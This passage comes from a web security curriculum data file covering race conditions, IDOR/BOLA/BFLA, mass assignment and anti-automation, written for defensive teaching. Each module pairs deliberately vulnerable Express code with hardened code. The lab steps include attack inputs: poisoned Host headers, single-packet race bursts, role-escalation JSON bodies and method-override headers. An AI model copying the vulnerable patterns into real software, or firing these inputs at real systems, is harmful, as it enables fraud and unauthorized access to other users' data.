      },
      {
        title: "Connection-State Routing Attacks",
        scenario:
          "Some proxies validate the Host header only on the first request of a keep-alive connection and then reuse the routing decision. The attacker sends a valid first request, then a second request on the same connection with `Host: 192.168.0.1` to reach an internal back-end.",
        mitigation:
          "Validate Host on every request, not per connection, and route by an explicit static server_name map. Test with Burp Repeater 'Send group in sequence (single connection)'.",
      },
    ],
    detection: [
      {
        source: "Edge proxy / load balancer access logs",
        signal:
          "Requests whose Host is not in the served domain list, Host values that are IPs, `localhost` or RFC 1918 ranges, duplicate Host headers, or absolute-form request lines whose authority differs from Host. Nginx `return 444` hits on the default server are a good counter. False positive: internet-wide scanners hitting the bare IP.",
      },
      {
        source: "Application logs",
        signal:
          "400 `Invalid Host header` rejects from the middleware, and any request to `/forgot-password` that carries `X-Forwarded-Host`, `X-Host` or `Forwarded: host=`. Alert when one client triggers resets for several different accounts.",
      },
      {
        source: "Email / auth service telemetry",
        signal:
          "Password reset emails whose link host differs from the canonical origin (check at send time), and reset tokens redeemed from an IP or ASN different from the requester shortly after send. Either means links were poisoned or intercepted.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger HTTP Host Header Attacks labs (password reset poisoning, web cache poisoning via dangling Host, routing-based SSRF, and host validation bypass).",
      tools: ["Burp Suite Repeater", "Burp Collaborator / interactsh", "Nginx"],
      verificationSteps: [
        "Send a password reset request with 'Host: interactsh.local' and separately with 'X-Forwarded-Host: interactsh.local' and inspect the generated email link.",
        "Test absolute-form URI ('GET https://target/ HTTP/1.1' + 'Host: evil.local') and duplicate Host headers against the edge proxy.",
        "Confirm invalid Host values receive HTTP 400/444 and reset links always resolve to the configured canonical domain.",
        "Run the vulnerable and hardened apps in local Docker containers with MailHog or Mailpit as the SMTP sink, repeat the poisoned request against both, and compare the link host in the captured emails.",
      ],
    },
    relatedIds: [13, 14, 20, 21],
  },
  {
    id: 23,
    slug: "23-race-condition-fail-closed-handling",
    stageId: 1,
    title: "Race Condition Testing & Fail-Closed Exception Handling",
    type: "Both",
    difficulty: "Advanced",
    summary:
      "Sending concurrent requests to bypass single-use limits (e.g., coupon reuse or double withdrawals), and defending via atomic transactions, rollbacks, and global fail-closed exception handlers.",
    mentalModel:
      "Time-of-Check to Time-of-Use (TOCTOU) race conditions exploit the microsecond collision window between reading a state invariant (balance >= amount, coupon_used == false) and committing the update. When 20 requests arrive simultaneously via HTTP/2 single-packet attacks, parallel workers all pass the check before any single write commits. Compounding this, OWASP Top 10:2025 A10 (Mishandling of Exceptional Conditions) highlights how uncaught errors or partial transaction failures cause systems to 'fail open', leaving funds credited without debits or bypassing authorization checks during timeouts.",
    standards: [
      "OWASP Top 10:2025 A10 Mishandling of Exceptional Conditions",
      "OWASP Top 10:2025 A06 Insecure Design",
      "OWASP ASVS 5.0 V2 Validation and Business Logic",
      "CWE-362 Concurrent Execution Using Shared Resource (Race Condition)",
    ],
    subtopics: [
      {
        title: "TOCTOU & Limit-Overrun Exploitation",
        explanation:
          "Classic flaws include redeeming a single-use gift card multiple times, withdrawing more than an account balance, or bypassing rate limits on MFA verification. Under sequential testing the endpoint behaves correctly, but parallel concurrency breaks the read-then-write assumption.",
        keyMechanism:
          "Exploit read-before-write gaps where two concurrent database transactions read the same initial state under READ COMMITTED isolation.",
      },
      {
        title: "HTTP/2 Single-Packet Attack Technique",
        explanation:
          "Network jitter normally spreads concurrent HTTP/1.1 requests across milliseconds, missing sub-millisecond collision windows. By multiplexing 20-30 HTTP/2 streams into one TCP packet (last-byte sync / single-packet attack), all requests reach the server parser in the exact same microsecond.",
        keyMechanism:
          "Hold final DATA/HEADERS frames in Burp Repeater 'Send group in parallel (single-packet attack)' to eliminate network jitter.",
      },
      {
        title: "Atomic Database Constraints & Optimistic/Pessimistic Locking",
        explanation:
          "Application-level mutexes fail across horizontally scaled pods. Correctness belongs in the database using atomic conditional updates ('UPDATE wallets SET balance = balance - $1 WHERE id = $2 AND balance >= $1'), unique constraint indexes for one-time tokens, or row-level locks ('SELECT ... FOR UPDATE').",
        keyMechanism:
          "Enforce invariants inside the storage engine using atomic conditional UPDATEs, UNIQUE constraints, or SERIALIZABLE/FOR UPDATE transactions.",
      },
      {
        title: "Fail-Closed Exception Handling & Transactional Rollback",
        explanation:
          "If an upstream fraud check times out, a signature verifier throws an unexpected exception, or step 2 of a transfer crashes, catch blocks must abort and roll back cleanly rather than returning 'allow = true' or leaving partial state committed. Global exception handlers must also avoid leaking stack traces.",
        keyMechanism:
          "Default-deny on any exception or timeout and wrap multi-step state mutations in ACID transactions with guaranteed rollback.",
      },
    ],
    practicalExample: {
      title: "Double-Spend TOCTOU vs. Atomic Conditional SQL Update and Fail-Closed Transaction",
      scenario:
        "A wallet withdrawal endpoint checks a user's balance in Node.js before deducting funds and fails open if an external ledger call throws an error.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "withdraw-vulnerable.ts",
        code: `export async function withdrawVulnerable(db: any, userId: string, amount: number) {
  // Vulnerable 1 (TOCTOU): concurrent requests read balance=100 simultaneously
  const { rows } = await db.query("SELECT balance FROM wallets WHERE user_id = $1", [userId]);
  if (rows[0].balance < amount) {
    throw new Error("Insufficient funds");
  }

  // Vulnerable 2: external audit call inside unguarded flow; fail-open catch ignores error
  try {
    await notifyExternalLedger(userId, amount);
  } catch {
    // Fails open silently on timeout!
  }

  await db.query("UPDATE wallets SET balance = balance - $1 WHERE user_id = $2", [
    amount,
    userId,
  ]);
}`,
        annotation:
          "Reads balance outside an atomic lock (allowing double-withdrawal via single-packet concurrency) and silently swallows ledger failures.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "withdraw-hardened.ts",
        code: `export async function withdrawHardened(
  pool: any,
  userId: string,
  amount: number,
  idempotencyKey: string
) {
  if (!Number.isSafeInteger(amount) || amount <= 0) {
    throw new Error("Invalid positive integer amount");
  }
  const client = await pool.connect();
  try {
    await client.query("BEGIN");

    // 1. Unique constraint prevents replay of the same operation
    await client.query(
      "INSERT INTO withdrawal_keys (user_id, key) VALUES ($1, $2)",
      [userId, idempotencyKey]
    );

    // 2. Atomic conditional update prevents negative balance even under full concurrency
    const res = await client.query(
      \`UPDATE wallets
       SET balance = balance - $1
       WHERE user_id = $2 AND balance >= $1
       RETURNING balance\`,
      [amount, userId]
    );
    if (res.rowCount !== 1) {
      throw new Error("Insufficient funds");
    }

    // 3. Fail-closed: any downstream failure rolls back the entire transaction
    await notifyExternalLedgerOrThrow(userId, amount, idempotencyKey);
    await client.query("COMMIT");
    return { balance: res.rows[0].balance };
  } catch (err) {
    await client.query("ROLLBACK");
    throw err;
  } finally {
    client.release();
  }
}`,
        annotation:
          "Combines an idempotency UNIQUE constraint, an atomic balance-checked UPDATE, and strict transaction rollback on any exception (fail-closed).",
      },
      walkthrough: [
        "In `withdrawVulnerable`, 20 parallel HTTP/2 requests all read `balance = 100` before any `UPDATE` executes, withdrawing 2000 from a 100 balance.",
        "In `withdrawHardened`, PostgreSQL acquires an exclusive row lock on the matching wallet during the single conditional `UPDATE`; concurrent queries queue behind it and observe the decremented balance.",
        "If `notifyExternalLedgerOrThrow` throws or times out, the `catch` block executes `ROLLBACK`, ensuring the wallet deduction and idempotency key never persist partially. For slow downstream APIs, persist an outbox row inside the same transaction so network latency does not hold DB locks.",
        "Verify by firing 20 single-packet requests with the same and distinct idempotency keys against a local lab, confirming exactly one withdrawal commits and injected downstream errors leave the balance untouched.",
      ],
    },
    caveats: [
      {
        title: "ORM Save Patterns Reintroduce TOCTOU",
        detail:
          "Fetching a model with `const w = await Wallet.findByPk(id)` and calling `w.balance -= 50; await w.save()` emits an unconditional `SET balance = 50`, silently overwriting concurrent updates unless optimistic version columns or atomic decrements are used.",
      },
      {
        title: "Multi-Endpoint Race Windows",
        detail:
          "Races also span distinct endpoints (e.g., uploading a malicious file in request A while a validation/AV scan hasn't finished in request B before execution or download).",
      },
      {
        title: "In-Memory Locks Fail in Multi-Instance Clusters",
        detail:
          "Using JavaScript async mutexes or Python threading.Lock only serializes requests inside one process; Kubernetes deployments with multiple pods require database locks or distributed Redlock/leases.",
      },
    ],
    edgeCases: [
      {
        title: "Session-Based Concurrency Serialization Masking Real Bugs",
        scenario:
          "PHP default file-based session locks serialize requests sharing the same PHPSESSID, making single-session race testing appear safe while parallel requests using two different sessions for the same user account still race.",
        mitigation:
          "Test race conditions using distinct authenticated sessions or bearer tokens belonging to the same account/tenant.",
      },
      {
        title: "Fail-Open Authorization Middleware on Dependency Timeout",
        scenario:
          "An auth middleware queries Redis for a token revocation list inside a try/catch that logs the timeout and calls `next()` to preserve availability, letting revoked tokens succeed during Redis outages.",
        mitigation:
          "Always fail closed (HTTP 503/401) in security-critical authorization, revocation, and fraud middleware when backing stores are unreachable.",
      },
      {
        title: "Non-Atomic Redis Check-Then-Act on Distributed Counters",
        scenario:
          "A coupon service calls Redis `GET uses` followed by `INCR uses` in two network round trips; 20 concurrent pods read `uses = 0` simultaneously and all redeem a single-use code.",
        mitigation:
          "Execute the threshold check and increment inside a single Redis Lua script (`EVALSHA`) or use `SET key value NX EX` for atomic single-use locks.",
      },
    ],
    detection: [
      {
        source: "Reverse proxy / API gateway logs",
        signal:
          "Burst of >=10 identical POST/PUT requests to value-bearing routes (withdraw, redeem, transfer) arriving within <50ms from one account or HTTP/2 connection.",
      },
      {
        source: "Database & application error logs",
        signal:
          "Spikes in unique-constraint violations (`23505` on idempotency keys), serialization failures (`40001`), deadlocks (`40P01`), or unhandled exceptions on transactional routes.",
      },
      {
        source: "Ledger reconciliation job telemetry",
        signal:
          "Scheduled invariant audit detecting negative wallet balances, duplicate coupon redemptions, or ledger debits diverging from external payout records (indicates silent fail-open drift).",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Complete PortSwigger Race Conditions labs (limit-overrun coupon reuse, multi-endpoint cart checkout race, and single-packet email confirmation race), then test a local Docker PostgreSQL + Node wallet service.",
      tools: ["Burp Suite Repeater (Single-Packet Attack)", "Turbo Intruder", "PostgreSQL"],
      verificationSteps: [
        "Group 20 identical coupon-redeem or withdrawal requests in Burp Repeater and send with 'Send group in parallel (single-packet attack)'.",
        "Verify only 1 request succeeds (HTTP 200) while the other 19 fail cleanly (HTTP 409/400) and final balance remains exact.",
        "Simulate a downstream timeout inside the transaction and verify the database rolls back completely with zero partial writes.",
        "Repeat the parallel burst using two distinct authenticated sessions for the same user account to confirm session-level locking is not masking an underlying race.",
      ],
    },
    relatedIds: [16, 24, 26, 30],
  },
  {
    id: 24,
    slug: "24-idor-bola-bfla-enforcement",
    stageId: 1,
    title: "IDOR / BOLA (API1) & BFLA (API5) Testing & Enforcement",
    type: "Both",
    difficulty: "Foundation",
    summary:
      "Substituting object IDs or calling admin HTTP methods to access other tenants' records or functions; mitigated by centralized server-side ownership and role checks (deny-by-default).",
    mentalModel:
      "Authentication proves who you are; Authorization proves what specific records (Object-Level: BOLA/IDOR) and administrative actions (Function-Level: BFLA) you are permitted to touch. Because APIs routinely pass object identifiers in URLs, query parameters, JSON bodies, and GraphQL arguments, relying on hidden UI buttons, unguessable UUIDs, or edge-gateway authentication leaves every endpoint vulnerable if the handler omits a per-object tenant/ownership predicate. Centralized deny-by-default policy enforcement binds every data query to the authenticated principal's tenant and role.",
    standards: [
      "OWASP Top 10:2025 A01 Broken Access Control",
      "OWASP API Security Top 10 API1:2023 Broken Object Level Authorization",
      "OWASP API Security Top 10 API5:2023 Broken Function Level Authorization",
      "CWE-639 Authorization Bypass Through User-Controlled Key",
    ],
    subtopics: [
      {
        title: "BOLA / IDOR Across Identifiers & Nested Resources",
        explanation:
          "Swapping '/api/invoices/1042' to '1043' tests horizontal privilege escalation. Even when top-level paths enforce ownership, secondary parameters like '?org_id=', GraphQL node IDs, or batch export IDs frequently omit ownership filters.",
        keyMechanism:
          "Scope every database lookup directly by both record ID AND authenticated tenant/owner ID (WHERE id = $1 AND org_id = $2).",
      },
      {
        title: "BFLA: Hidden Admin Endpoints & HTTP Method Abuse",
        explanation:
          "Broken Function Level Authorization occurs when regular user tokens can invoke '/api/admin/users' or send 'DELETE /api/users/42' because UI hides the button or middleware only guards GET/POST while allowing PATCH/DELETE.",
        keyMechanism:
          "Enforce explicit role/capability policies on every route and HTTP verb with deny-by-default middleware.",
      },
      {
        title: "Systematic Cross-Account Matrix Testing",
        explanation:
          "Automated scanners struggle to understand tenant ownership semantics. Security engineers capture authenticated traffic as User A (low privilege), replay every endpoint using User B's token (same role, different tenant) and an unauthenticated session, and diff response statuses and payloads.",
        keyMechanism:
          "Use Burp Autorize or API integration test suites asserting 403/404 for cross-tenant and lower-privilege actors on every route.",
      },
      {
        title: "Centralized Policy Enforcement & RLS Defense-in-Depth",
        explanation:
          "Scattering manual `if (record.userId !== req.user.id)` checks in every controller leads to human omission. Mature backends enforce centralized authorization decorators/PDP checks and backstop them with PostgreSQL Row-Level Security (RLS) tied to session tenant variables.",
        keyMechanism:
          "Pair centralized RBAC/ABAC policy middleware with database Row-Level Security so cross-tenant reads fail even if a query omits a WHERE clause.",
      },
    ],
    practicalExample: {
      title: "BOLA/BFLA Vulnerable Express Routes vs. Tenant-Scoped Query & Role Guard",
      scenario:
        "A SaaS ticketing API lets users fetch tickets by ID and admins export all tenant users, but lacks ownership scoping and role checks.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "tickets-vulnerable.ts",
        code: `import express from "express";
const app = express();

// Vulnerable 1 (BOLA / API1): checks auth, never verifies ticket belongs to req.user.orgId
app.get("/api/tickets/:id", requireAuth, async (req, res) => {
  const ticket = await db.tickets.findUnique({ where: { id: req.params.id } });
  return res.json(ticket);
});

// Vulnerable 2 (BFLA / API5): admin export route missing requireRole("admin")
app.delete("/api/orgs/:orgId/users/:userId", requireAuth, async (req, res) => {
  await db.users.delete({ where: { id: req.params.userId } });
  return res.status(204).end();
});`,
        annotation:
          "Any logged-in user can read arbitrary tenants' tickets and delete users in other organizations.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "tickets-hardened.ts",
        code: `import express from "express";
const app = express();

function requireRole(...roles: string[]) {
  return (req: express.Request, res: express.Response, next: express.NextFunction) => {
    if (!req.user || !roles.includes(req.user.role)) {
      return res.status(403).json({ error: "Forbidden" });
    }
    next();
  };
}

// Hardened 1: tenant ownership derived solely from verified session token (req.user.orgId)
app.get("/api/tickets/:id", requireAuth, async (req, res) => {
  const ticket = await db.tickets.findFirst({
    where: { id: req.params.id, orgId: req.user.orgId },
  });
  if (!ticket) return res.status(404).json({ error: "Not found" });
  return res.json(ticket);
});

// Hardened 2: explicit role guard + tenant-scoped deletion
app.delete("/api/users/:userId", requireAuth, requireRole("admin"), async (req, res) => {
  const deleted = await db.users.deleteMany({
    where: { id: req.params.userId, orgId: req.user.orgId },
  });
  if (deleted.count === 0) return res.status(404).json({ error: "Not found" });
  return res.status(204).end();
});`,
        annotation:
          "Derives orgId exclusively from req.user (never URL params), scopes every query by orgId, and enforces requireRole('admin') on privileged actions.",
      },
      walkthrough: [
        "In `tickets-vulnerable.ts`, `requireAuth` confirms a valid JWT, but `findUnique` looks up by `id` alone, leaking other organizations' tickets.",
        "In `tickets-hardened.ts`, `GET /api/tickets/:id` filters by both `id` and `req.user.orgId`, returning HTTP 404 so attackers cannot confirm whether an external ID exists.",
        "The `DELETE` route removes the client-supplied `:orgId` path parameter, applies `requireRole('admin')`, and binds deletion strictly to the admin's own organization.",
        "Backstop controller predicates with PostgreSQL Row-Level Security (`SET LOCAL app.current_org_id`) and run cross-tenant CI tests asserting HTTP 403/404 for every endpoint.",
      ],
    },
    caveats: [
      {
        title: "UUIDs Do Not Fix BOLA",
        detail:
          "Relying on UUIDv4 instead of authorization checks ('security by obscurity') fails whenever UUIDs leak in Referer headers, shared links, audit logs, or GraphQL edge lists.",
      },
      {
        title: "Returning 403 vs 404 Leaks Existence",
        detail:
          "Returning 403 Forbidden for another tenant's ID and 404 Not Found for nonexistent IDs acts as an existence oracle; prefer consistent 404 responses for unauthorized object lookups.",
      },
      {
        title: "Middleware Ordering and Path Normalization Bypasses",
        detail:
          "Spring/Nginx path differences such as '/api/admin;/users' or '/api/Admin/users' can bypass case-sensitive URL prefix checks while still matching backend controllers.",
      },
    ],
    edgeCases: [
      {
        title: "HTTP Method Override & HEAD Bypassing BFLA Guards",
        scenario:
          "A proxy blocks 'DELETE /api/users/5' for non-admins, yet the backend framework honors 'POST /api/users/5' with header 'X-HTTP-Method-Override: DELETE' or executes GET logic on HEAD requests.",
        mitigation:
          "Disable X-HTTP-Method-Override unless explicitly required, and attach authorization checks at the controller/handler action level rather than URL regex filters.",
      },
      {
        title: "Indirect BOLA via Nested Child IDs",
        scenario:
          "An API verifies ownership of `/projects/:projectId`, yet accepts `attachmentId` inside the JSON body (`{ \"attachmentId\": 999 }`) and links another tenant's private file into the attacker's project.",
        mitigation:
          "Validate tenant ownership for every referenced primary and foreign key ID in path, query, and body parameters.",
      },
      {
        title: "Batch Export & GraphQL Global Node ID BOLA",
        scenario:
          "Single-record `GET /api/tickets/:id` enforces `orgId`, yet `POST /api/tickets/export` accepts `{ \"ids\": [101, 999] }` or a GraphQL `node(id: ...)` resolver fetches objects by global ID without repeating the tenant filter.",
        mitigation:
          "Push tenant scoping into the repository layer and PostgreSQL RLS so single, batch, export, and GraphQL resolvers inherit identical ownership checks.",
      },
    ],
    detection: [
      {
        source: "API gateway / reverse proxy logs",
        signal:
          "Single authenticated user probing >=20 sequential or distinct resource IDs that return HTTP 403/404 within 5 minutes, or non-admin tokens calling `/admin/*` paths or `DELETE`/`PATCH` verbs.",
      },
      {
        source: "Application authorization audit logs",
        signal:
          "Denied access events recording `actorId`, `actorOrgId`, and cross-tenant target IDs, plus any request carrying `X-HTTP-Method-Override` or `X-Original-URL` headers.",
      },
      {
        source: "CI integration & contract test logs",
        signal:
          "Automated multi-tenant authorization matrix failures when a new route lacks a role guard or returns HTTP 200 to a second tenant's session token.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run crAPI or OWASP Juice Shop locally in Docker with Burp Suite Autorize configured with two tenant sessions and an unauthenticated profile to audit every REST and GraphQL route.",
      tools: ["Burp Suite Autorize", "OWASP ZAP", "Postman / Bruno", "PostgreSQL RLS"],
      verificationSteps: [
        "Configure Autorize with User B's cookie/JWT while browsing all features as User A; inspect every 'Bypassed!' flag.",
        "Replay admin actions (`POST`/`PUT`/`PATCH`/`DELETE`) using a standard user token and test `X-HTTP-Method-Override` headers.",
        "Write automated integration tests asserting HTTP 403/404 for cross-tenant IDs on every endpoint in CI.",
        "Submit a secondary tenant's object IDs inside batch export arrays and nested foreign-key body fields (`attachmentId`, `orgId`) and confirm HTTP 404/403 with zero leaked rows.",
      ],
    },
    relatedIds: [23, 25, 28, 30, 83],
  },
  {
    id: 25,
    slug: "25-bopla-mass-assignment-protection",
    stageId: 1,
    title: "BOPLA / Mass Assignment Protection (API3)",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Preventing attackers from reading hidden fields or overwriting privileged properties (such as isAdmin or balance) by enforcing explicit role-based DTO allowlists on reads and writes.",
    mentalModel:
      "OWASP API3:2023 unified Excessive Data Exposure and Mass Assignment into Broken Object Property Level Authorization (BOPLA) because both stem from the exact same mistake: binding raw database entities directly to HTTP requests and responses. On writes, passing req.body straight into ORM create/update calls lets attackers overwrite sensitive properties like 'role', 'isVerified', or 'credits'. On reads, serializing full ORM objects leaks internal columns such as 'passwordHash', 'mfaSecret', or internal moderation notes even when the UI never renders them.",
    standards: [
      "OWASP API Security Top 10 API3:2023 Broken Object Property Level Authorization",
      "OWASP Top 10:2025 A01 Broken Access Control",
      "OWASP ASVS 5.0 V8 Authorization",
      "CWE-915 Improperly Controlled Modification of Dynamically-Determined Object Attributes",
    ],
    subtopics: [
      {
        title: "Write-Side Mass Assignment Defense via Input DTOs",
        explanation:
          "Accepting arbitrary JSON fields into ORM updates (`User.update(req.body)`) allows privilege escalation (`{\"role\":\"admin\"}`) or financial tampering (`{\"discount\":100}`). Strict Data Transfer Objects (DTOs) parsed through Zod, Pydantic, or TypeScript class-validator drop or reject unpermitted properties before database interaction.",
        keyMechanism:
          "Pick only explicit user-editable fields into an allowlisted DTO and reject unexpected properties with strict schema parsing.",
      },
      {
        title: "Read-Side Property Filtering (Excessive Data Exposure)",
        explanation:
          "Returning `res.json(user)` from a database query frequently leaks password hashes, internal flags, or PII of other users in comments/orders. APIs must project explicit response schemas per caller role rather than relying on frontend components to hide fields.",
        keyMechanism:
          "Define explicit output serializer schemas (e.g., PublicProfileDTO vs SelfProfileDTO) and select only required columns at the database layer.",
      },
      {
        title: "Role-Based & State-Based Property Authorization",
        explanation:
          "Different roles and lifecycle states permit different fields: an admin can modify 'planTier', whereas a standard user can only edit 'displayName', and an invoice amount becomes immutable once status reaches 'paid'. Enforce property-level checks dynamically per role and state.",
        keyMechanism:
          "Select distinct input/output schemas mapped to the caller's verified role and resource state.",
      },
      {
        title: "Disabling Auto-Binding on Nested Relations",
        explanation:
          "ORMs like Prisma, Rails ActiveRecord, Mongoose, and Spring Data support nested writes (`{\"organization\": {\"plan\": \"enterprise\"}}`). Without strict field whitelisting on nested schemas, attackers modify parent or sibling tables through a child endpoint.",
        keyMechanism:
          "Disallow nested ORM relation payloads from untrusted JSON unless validated by dedicated nested schemas.",
      },
    ],
    practicalExample: {
      title: "Explicit Read/Write DTO Projection with Zod and Prisma",
      scenario:
        "A user profile endpoint originally passed req.body directly to Prisma update and returned the entire User database row.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "profile-vulnerable.ts",
        code: `import express from "express";
const app = express();

app.patch("/api/me", requireAuth, async (req, res) => {
  // Vulnerable 1 (Mass Assignment): req.body can include { role: "admin", emailVerified: true }
  // Vulnerable 2 (Excessive Data Exposure): returns passwordHash and mfaSecret in JSON
  const updated = await prisma.user.update({
    where: { id: req.user.id },
    data: req.body,
  });
  return res.json(updated);
});`,
        annotation:
          "Forwards unvalidated req.body directly into Prisma data and returns the entire database model.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "profile-hardened.ts",
        code: `import express from "express";
import { z } from "zod";

const app = express();

// Explicit write allowlist for standard users
const UpdateSelfSchema = z
  .object({
    displayName: z.string().min(1).max(80).optional(),
    timezone: z.string().max(64).optional(),
  })
  .strict();

// Explicit read projection (never fetches or returns secrets)
const SELF_PUBLIC_SELECT = {
  id: true,
  email: true,
  displayName: true,
  timezone: true,
  role: true,
} as const;

app.patch("/api/me", requireAuth, async (req, res) => {
  const parsed = UpdateSelfSchema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid or disallowed properties" });
  }

  const updated = await prisma.user.update({
    where: { id: req.user.id },
    data: parsed.data,
    select: SELF_PUBLIC_SELECT,
  });
  return res.json(updated);
});`,
        annotation:
          "Uses Zod .strict() to reject unpermitted write fields like 'role' and Prisma select projection to prevent leaking passwordHash or mfaSecret.",
      },
      walkthrough: [
        "In `profile-vulnerable.ts`, sending `{\"role\":\"admin\",\"credits\":99999}` updates privileged columns and returns sensitive secrets in the response.",
        "In `profile-hardened.ts`, `UpdateSelfSchema.strict()` rejects any key outside `displayName` and `timezone` with HTTP 400.",
        "Prisma's `select` clause fetches and serializes only `SELF_PUBLIC_SELECT` columns, ensuring `passwordHash` and `mfaSecret` never leave the database.",
        "Verify by sending `PATCH /api/me` with `{ \"displayName\": \"Alex\", \"role\": \"admin\" }` to both versions; the hardened handler returns HTTP 400 and leaves `role` unchanged.",
      ],
    },
    caveats: [
      {
        title: "Schema Strip Mode vs Strict Rejection",
        detail:
          "Default Zod or class-validator modes silently strip unknown keys instead of returning 400; while stripping protects writes, strict rejection makes automated abuse attempts observable in logs.",
      },
      {
        title: "GraphQL Introspection Exposes Hidden Fields",
        detail:
          "GraphQL resolvers sharing a single User type across public and private queries often expose fields like internalNotes or email unless field-level authorization checks run inside each resolver.",
      },
      {
        title: "Schema Evolution Leaks New Columns Under Denylist Omission",
        detail:
          "Endpoints that serialize ORM entities with denylists (`omit: ['passwordHash']`) automatically expose newly added sensitive columns such as `mfaRecoveryCodes` or `stripeCustomerId`; always use explicit allowlist projections.",
      },
    ],
    edgeCases: [
      {
        title: "Nested Relation Overwrite via ORM Connect/Update",
        scenario:
          "A developer whitelists top-level keys manually via spread (`{ name: req.body.name, address: req.body.address }`) without validating `address`, allowing Prisma nested `{ address: { update: { ... } } }` injection.",
        mitigation:
          "Validate every nested object recursively with explicit schemas rather than shallow top-level destructuring.",
      },
      {
        title: "JSON Merge Patch (RFC 7396) & Spread Defaults",
        scenario:
          "Doing `Object.assign(existingUser, req.body)` or `{ ...existingUser, ...req.body }` overwrites immutable fields (`id`, `orgId`, `isAdmin`) before validation runs.",
        mitigation:
          "Parse untrusted input into a dedicated DTO first and copy only allowlisted fields onto the domain entity.",
      },
      {
        title: "Content-Type & Request-Bag Merging Bypassing DTO Validation",
        scenario:
          "Middleware merges `req.query` and `req.body` or accepts `application/x-www-form-urlencoded` (`user[role]=admin`) on a route whose JSON schema validator only inspects `application/json` payloads.",
        mitigation:
          "Enforce `Content-Type: application/json` strictly on JSON endpoints and pass only the schema-parsed DTO object into ORM calls.",
      },
    ],
    detection: [
      {
        source: "Application validation logs",
        signal:
          "Spikes in HTTP 400 schema rejections citing privileged or internal property names (`role`, `isAdmin`, `permissions`, `balance`, `orgId`, `emailVerified`) from authenticated clients.",
      },
      {
        source: "Database audit / CDC logs",
        signal:
          "Modifications to sensitive columns (`role`, `plan_tier`, `credits`, `email_verified`) originating from non-admin API handlers or standard user sessions.",
      },
      {
        source: "CI OpenAPI & response contract tests",
        signal:
          "Automated serializer tests alerting when any public or self-profile response contains restricted fields (`passwordHash`, `mfaSecret`, `internalNotes`) or undeclared OpenAPI properties.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Audit an OpenAPI spec and a local Express/FastAPI app in Docker to identify write-side mass assignment and read-side over-exposure, then enforce DTOs across all endpoints.",
      tools: ["Burp Suite Param Miner", "OWASP ZAP", "Zod / Pydantic", "Semgrep"],
      verificationSteps: [
        "Inspect `GET` responses on user, order, and team endpoints for unrendered fields like `internalFlags`, tokens, or other users' emails.",
        "Fuzz `PATCH`/`PUT`/`POST` bodies with privileged property names (`role`, `isAdmin`, `is_staff`, `balance`, `verified`) discovered from `GET` payloads.",
        "Confirm strict DTO validation returns HTTP 400 on extra fields and response schemas omit sensitive columns.",
        "Send nested ORM relation payloads (`{ \"organization\": { \"update\": { \"plan\": \"enterprise\" } } }`) and form-encoded bodies against the hardened endpoint and verify HTTP 400/415 rejection.",
      ],
    },
    relatedIds: [5, 19, 24, 27],
  },
  {
    id: 26,
    slug: "26-sensitive-business-flow-anti-automation",
    stageId: 1,
    title: "Sensitive Business Flow & Anti-Automation Defense (API6)",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Stopping automated scalping, credential stuffing, and workflow abuse through stateful checks, CAPTCHA, device fingerprinting, behavioral analysis, and step-up friction.",
    mentalModel:
      "Even when an API has zero injection bugs and perfect BOLA/BOPLA enforcement, attackers can cause severe financial and operational harm by automating legitimate business flows faster or in a different order than human users: scalping limited inventory, farming referral bonuses, exhausting SMS OTP budgets (SMS pumping), or stuffing stolen credentials. OWASP API6:2023 protects sensitive business flows by shifting from static stateless checks to stateful workflow progression, multi-dimensional identity/behavioral telemetry, and adaptive step-up friction.",
    standards: [
      "OWASP API Security Top 10 API6:2023 Unrestricted Access to Sensitive Business Flows",
      "OWASP Top 10:2025 A06 Insecure Design",
      "OWASP Automated Threats to Web Applications (OAT)",
    ],
    subtopics: [
      {
        title: "Identifying High-Value Sensitive Business Flows",
        explanation:
          "Not every endpoint carries equal automation risk. High-risk flows include account registration, login/password reset, SMS/email OTP dispatch, limited-edition checkout, coupon redemption, ticket reservation, and referral rewards.",
        keyMechanism:
          "Tag sensitive flows in API specifications and attach adaptive anti-automation policies at the gateway and business-logic layers.",
      },
      {
        title: "Stateful Workflow Integrity & Step Skipping",
        explanation:
          "Bots routinely skip UI steps, calling POST /api/checkout/confirm directly without acquiring a cart reservation token or passing prerequisite verification steps. Server-side state machines must cryptographically verify step completion.",
        keyMechanism:
          "Issue single-use signed workflow tokens (tied to user/session) confirming Step N completed before Step N+1 executes.",
      },
      {
        title: "Multi-Signal Rate Limiting Beyond Source IP",
        explanation:
          "Residential proxy botnets rotate thousands of IPs per minute, making IP-only limits ineffective. Effective throttling keys on multiple dimensions simultaneously: user ID, account email/phone, device fingerprint, ASN/subnet, and JA4 TLS fingerprint.",
        keyMechanism:
          "Combine sliding-window limits across account identifier, phone prefix (anti-SMS pumping), JA4 client fingerprint, and IP subnet.",
      },
      {
        title: "Adaptive Step-Up Friction & Proof-of-Human Challenges",
        explanation:
          "Rather than blocking or irritating every user with CAPTCHAs, risk engines score telemetry (headless browser artifacts, impossible velocity, disposable emails) and trigger Turnstile/WebAuthn step-up verification or queuing only on anomalous traffic.",
        keyMechanism:
          "Bind human-verification tokens to a single action, IP/session, and short TTL, verifying them server-side and invalidating after one use.",
      },
    ],
    practicalExample: {
      title: "Multi-Dimensional Anti-Automation Guard for OTP Dispatch",
      scenario:
        "An API endpoint sends SMS OTP codes without multi-key rate limits or server-side Turnstile verification, leaving it exposed to SMS toll-fraud pumping and automated account creation.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "otp-vulnerable.ts",
        code: `import express from "express";
const app = express();

// Vulnerable: relies solely on client UI cooldown and per-IP rate limit
app.post("/api/auth/send-otp", ipRateLimit(100), async (req, res) => {
  const { phone } = req.body;
  // Rotating proxy botnet sends 10,000 requests across 10,000 IPs to premium-rate numbers
  await smsProvider.sendOtp(phone);
  res.json({ sent: true });
});`,
        annotation:
